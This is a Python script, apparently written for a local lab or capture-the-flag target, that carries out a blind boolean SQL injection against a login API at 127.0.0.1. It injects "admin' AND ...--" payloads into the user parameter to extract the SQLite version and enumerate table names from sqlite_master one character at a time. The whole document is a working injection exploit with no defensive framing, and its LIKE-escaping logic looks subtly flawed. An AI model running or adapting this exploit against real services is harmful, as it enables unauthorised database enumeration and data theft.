import urllib.request
import urllib.parse
import string

def test_user(payload):
    url = "http://127.0.0.1:26787/api/login?user=" + urllib.parse.quote(payload) + "&name=test"
    try:
        with urllib.request.urlopen(url, timeout=5) as r:
            data = r.read().decode()
            return data
    except:
        return None

def is_true(payload):
    r = test_user(payload)
    if r is None:
        return False
    return "' AND" not in r and "' OR" not in r

# The issue is that single quotes inside the SQL string are causing syntax issues
# Let's use LIKE with wildcards to extract data
# sqlite_version() LIKE '3%' works, so let's use LIKE with patterns

# sqlite_version() - first char
print("=== SQLite version extraction via LIKE ===")
chars = "0123456789."
version = ""
for pos in range(1, 10):
    found = False
    for c in chars:
        # Use LIKE with character class or just prefix matching
        pattern = version + c
        # Escape SQL single quotes in pattern (not likely for version but safe)
        safe_pattern = pattern.replace("'", "''")
        payload = f"admin' AND sqlite_version() LIKE '{safe_pattern}%'--"
        if is_true(payload):
            version += c
            found = True
            print(f"  Position {pos}: '{c}' -> version so far: {version}")
            break
    if not found:
        break

print(f"SQLite version: {version}")

# Now extract table names - use LIKE with prefix
print("\n=== Table extraction ===")
for tbl_idx in range(0, 5):
    # Get table name length first
    found_len = None
    for length in range(1, 50):
        payload = f"admin' AND (SELECT length(name) FROM sqlite_master WHERE type='table' ORDER BY name LIMIT 1 OFFSET {tbl_idx})={length}--"
        if is_true(payload):
            found_len = length
            print(f"Table {tbl_idx} name length: {length}")
            break
    
    if found_len is None:
        # Check if tables exist
        payload = f"admin' AND (SELECT count(*) FROM sqlite_master WHERE type='table')>{tbl_idx}--"
        if not is_true(payload):
            print(f"No more tables after index {tbl_idx-1}")
            break
        print(f"Table {tbl_idx}: length check failed, trying different approach")
        continue
    
    # Extract table name using LIKE prefix matching
    tbl_name = ""
    for pos in range(1, found_len + 1):
        for c in string.printable:
            if c in "'\"\\\n\r\t\x0b\x0c":
                continue
            c_repr = c
            if c == '%':
                c_repr = '\\%'
            elif c == '_':
                c_repr = '\\_'
            test_name = tbl_name + c
            # Use LIKE to check prefix
            safe_prefix = test_name.replace("'", "''").replace("%", "\\%").replace("_", "\\_")
            payload = f"admin' AND (SELECT name FROM sqlite_master WHERE type='table' ORDER BY name LIMIT 1 OFFSET {tbl_idx}) LIKE '{safe_prefix}%'--"
            if is_true(payload):
                tbl_name += c
                print(f"  Table {tbl_idx} char {pos}: '{c}' -> '{tbl_name}'")
                break
        else:
            # If no match, try hex character
            print(f"  Table {tbl_idx} char {pos}: no match found")
            break
    
    print(f"  Table {tbl_idx}: '{tbl_name}'")
    
print("\nDone")

